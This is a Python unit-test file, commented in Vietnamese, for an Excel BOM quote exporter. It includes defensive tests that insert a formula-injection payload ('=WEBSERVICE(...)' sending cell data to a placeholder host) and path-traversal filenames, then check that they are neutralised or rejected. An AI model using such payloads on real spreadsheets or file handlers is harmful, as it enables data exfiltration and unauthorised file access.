"""Xuất Excel khung BOM (danh mục mockup, outputs/ tạm)."""
import shutil
import sys
import tempfile
import unittest
from datetime import date
from pathlib import Path

import openpyxl

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent))
from app import export  # noqa: E402
from app.bom import kho, khop, xuat  # noqa: E402
from bom_helpers import dong, mo_db_danh_muc  # noqa: E402

HOM_NAY = date(2026, 10, 3)
COT = ["STT", "Tên gốc", "Mã gốc", "Hãng gốc", "ĐVT", "SL", "Mã Tengen", "Tên", "Thông số", "Nguồn",
       "Trạng thái", "Ghi chú", "Mã script ban đầu", "Tồn MB", "Tồn MN", "Tổng tồn", "Thiếu",
       "Giá List", "Giá đại lý", "Thành tiền", "Phương án khác"]


class XuatCase(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self._goc = export.OUT_DIR
        export.OUT_DIR = self.tmp / "outputs"
        self.addCleanup(setattr, export, "OUT_DIR", self._goc)
        self.conn = mo_db_danh_muc(self.tmp)
        self.addCleanup(self.conn.close)
        self.dm = khop.DanhMuc.tu_db(self.conn)
        self.bh = khop.BaiHoc.tu_ds(kho.danh_sach(self.conn, "da_duyet"))
        self.dong = dong(("MCB 3P 20A 6kA", "", 16), ("MCCB 3P 175A 30kA", "", 2), ("Contactor 3P 25A", "", 4),
                         ("Công tơ 3P", "", 1), ("MCB 1P 20A 6kA", "NXB-63 1P C20 6kA", 1478),
                         ("Đèn báo pha", "", 2), ("RCBO 1P+N 25A 30mA 6kA", "", 3))
        self.kq = khop.khop_bom(self.dong, self.dm, self.bh)

    def id_(self, model):
        return next(p.sku_id for p in self.dm.ds if p.model == model)

    def ghi(self, kq=None, them=(), ten="testbaogia.xlsx"):
        return xuat.ghi(self.dong, kq or self.kq, list(them), self.kq, self.dm,
                        {"Đầu vào": ten, "Trạng thái Claude": "bo_qua"}, ten, HOM_NAY)

    def doc(self, ten):
        return openpyxl.load_workbook(export.OUT_DIR / ten)



class TestChuBatDauBangDauBang(XuatCase):
    """Review #4: chữ của khách / Claude mở đầu bằng "=" không được thành công thức Excel."""

    def test_chu_khach_khong_thanh_cong_thuc(self):
        self.dong[0].ten = '=WEBSERVICE("https://x/?"&S2)'
        self.dong[0].ma = "=1+1"
        ten = xuat.ghi(self.dong, self.kq, [], self.kq, self.dm,
                       {"Nhận xét của Claude": "=HYPERLINK(\"x\")"}, "a.xlsx", HOM_NAY)
        wb = self.doc(ten)
        ws = wb["BOM"]
        self.assertEqual(ws.cell(2, 2).value, '=WEBSERVICE("https://x/?"&S2)')
        self.assertEqual(ws.cell(2, 2).data_type, "s")
        self.assertEqual(ws.cell(2, 3).data_type, "s")
        self.assertEqual(wb["Tóm tắt"].cell(1, 2).data_type, "s")
        self.assertEqual(ws.cell(2, 20).data_type, "f")           # thành tiền vẫn là công thức

class TestSlug(unittest.TestCase):
    def test_slug(self):
        self.assertEqual(xuat.slug("testbaogia.xlsx"), "testbaogia")
        self.assertEqual(xuat.slug("BOM Công trình Khách Ẩn (v2).xlsx"), "BOM-Cong-trinh-Khach-An-v2")
        self.assertEqual(xuat.slug(None), "dan-chu")
        self.assertEqual(xuat.slug("đường"), "duong")
        self.assertEqual(len(xuat.slug("x" * 60 + ".pdf")), 40)
        self.assertEqual(xuat.slug("((()))"), "bom")


class TestGhi(XuatCase):
    def test_ghi_bom_mau(self):
        ten = self.ghi()
        self.assertEqual(ten, "BOM_testbaogia_261003.xlsx")
        wb = self.doc(ten)
        self.assertEqual(wb.sheetnames, ["BOM", "Tóm tắt"])
        ws = wb["BOM"]
        self.assertEqual([c.value for c in ws[1]], COT)
        self.assertEqual(ws["G2"].value, "MB1-63 3P C20")
        self.assertEqual(ws["R2"].value, 1270)                  # giá mockup
        self.assertEqual(ws["T2"].value, "=F2*R2")
        self.assertEqual(ws["J2"].value, "Script")
        tong = [r for r in ws.iter_rows(values_only=True) if r[1] == "Tổng tiền (giá List)"]
        self.assertEqual(len(tong), 1)
        self.assertTrue(str(tong[0][19]).startswith("=SUM(T2:T"))
        self.assertEqual(ws["Q6"].value, 1478 - 1354)            # thiếu = SL − tổng tồn
        tt = {r[0]: r[1] for r in wb["Tóm tắt"].iter_rows(values_only=True)}
        self.assertEqual(tt["Trạng thái Claude"], "bo_qua")

    def test_dong_them_sau_dong_goc(self):
        den = self.id_("MD-22 AC220V Yellow")
        them = [(3, khop.KetQua(stt=3, sku_id=den, trang_thai="Claude thêm", muc="chac",
                                nguon="claude_them", ly_do="thiếu đèn"), 2)]
        ws = self.doc(self.ghi(them=them))["BOM"]
        self.assertEqual(ws["A5"].value, "3a")
        self.assertEqual(ws["G5"].value, "MD-22 AC220V Yellow")
        self.assertEqual(ws["J5"].value, "Claude thêm")
        self.assertEqual(ws["F5"].value, 2)
        self.assertEqual(ws["A6"].value, 4)

    def test_ma_script_ban_dau_chi_khi_doi(self):
        import copy
        kq = copy.deepcopy(self.kq)
        kq[1].sku_id, kq[1].nguon, kq[1].ly_do = self.id_("MK1-250L 3P 200A"), "claude_sua", "cố định"
        ws = self.doc(self.ghi(kq=kq))["BOM"]
        self.assertEqual(ws["M3"].value, "MK1E-250M 3P 250A [100-250]")
        self.assertIsNone(ws["M2"].value)
        self.assertIn("cố định", ws["L3"].value)

    def test_dong_nhom(self):
        self.dong.insert(0, dong("x")[0])
        self.dong[0].ten, self.dong[0].nhom = "TỦ ĐIỆN MSB", True
        self.kq.insert(0, khop.KetQua(stt=self.dong[0].stt, trang_thai="Nhóm", muc="chac"))
        ws = self.doc(self.ghi())["BOM"]
        self.assertEqual(ws["B2"].value, "TỦ ĐIỆN MSB")
        self.assertTrue(ws["B2"].font.bold)
        self.assertIsNone(ws["T2"].value)

    def test_ten_trung_them_hau_to(self):
        a, b = self.ghi(), self.ghi()
        self.assertEqual((a, b), ("BOM_testbaogia_261003.xlsx", "BOM_testbaogia_261003-2.xlsx"))


class TestTenHopLe(unittest.TestCase):
    def test_ten_bom(self):
        self.assertTrue(export.TEN_HOP_LE.match("BOM_testbaogia_261003.xlsx"))
        self.assertTrue(export.TEN_HOP_LE.match("BOM_dan-chu_261003-12.xlsx"))
        for xau in ("BOM_../x_261003.xlsx", "BOM_a b_261003.xlsx", "BOM__261003.xlsx",
                    "BOM_" + "x" * 41 + "_261003.xlsx", "BOM_x_261003.exe"):
            with self.subTest(ten=xau):
                self.assertIsNone(export.TEN_HOP_LE.match(xau))

    def test_open_file_chan_duong_dan(self):
        for xau in ("../data/productplanner.db", "BOM_x_261003.xlsx/../../a", None):
            with self.subTest(ten=xau):
                with self.assertRaises(ValueError):
                    export.open_file(xau)


if __name__ == "__main__":
    unittest.main()
